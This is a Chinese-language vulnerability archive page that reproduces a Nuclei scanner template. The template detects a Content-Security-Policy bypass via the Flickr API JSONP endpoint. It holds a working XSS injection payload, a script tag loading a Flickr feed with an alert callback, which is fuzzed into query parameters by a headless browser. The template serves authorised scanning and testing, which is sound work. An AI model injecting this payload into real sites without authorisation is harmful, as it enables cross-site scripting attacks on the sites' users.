---
title: 'flickr-api-csp-bypass: Content-Security-Policy Bypass - Flickr API'
cve: ''
severity: 中危
type: ''
vendor: ''
product: flickr-api-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/flickr-api-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/M-96FBBioPmTZo8KA0sahOUz6Kvq6QfBiApjzOZTgVVCLwLyzkHfUt2TWj9_CGNXRtU2UhajdJeIuv7HvU09uDViJ9brm7DYi4VTi53fDkB9Rlw
references:
- https://phabricator.wikimedia.org/T135963
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.ioactive.com/wp-content/uploads/2012/08/flickr_api_signature_forgery.pdf
- https://martin.kleppmann.com/2009/01/26/flickr-api-security-weakness-and-thoughts-about-web-apis-in-general.html
---

# flickr-api-csp-bypass: Content-Security-Policy Bypass - Flickr API

> 数据来源：[BiuPoC](https://poc.biu.life/ti/M-96FBBioPmTZo8KA0sahOUz6Kvq6QfBiApjzOZTgVVCLwLyzkHfUt2TWj9_CGNXRtU2UhajdJeIuv7HvU09uDViJ9brm7DYi4VTi53fDkB9Rlw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：flickr-api-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: flickr-api-csp-bypass

info:
  name: Content-Security-Policy Bypass - Flickr API
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,flickr-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "flickr.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: flickr_api_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://api.flickr.com/services/feeds/photos_friends.gne?user_id=44979707@N00&friends=0&display_all=1&format=json&jsoncallback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "flickr_api_csp_xss == true"
# digest: 4a0a004730450220021d881842900de8f12c7cb4794c4bb0124d2ab1ca50bd26643b2227599158f7022100d497f8efba7d0bc1f8fa1007daf345824a5f9266e42b5c20bcd39ef5af202ce2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_flickr-api-csp-bypass-content-security-policy-bypass-flickr-api.yaml`](../../pocs/2025/2025_flickr-api-csp-bypass-content-security-policy-bypass-flickr-api.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/flickr-api-csp-bypass.yaml
- https://phabricator.wikimedia.org/T135963
- https://github.com/renniepak/CSPBypass
- https://cspbypass.com/
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://hurricanelabs.com/blog/bypassing-csp-with-jsonp-endpoints/
- https://www.ioactive.com/wp-content/uploads/2012/08/flickr_api_signature_forgery.pdf
- https://martin.kleppmann.com/2009/01/26/flickr-api-security-weakness-and-thoughts-about-web-apis-in-general.html
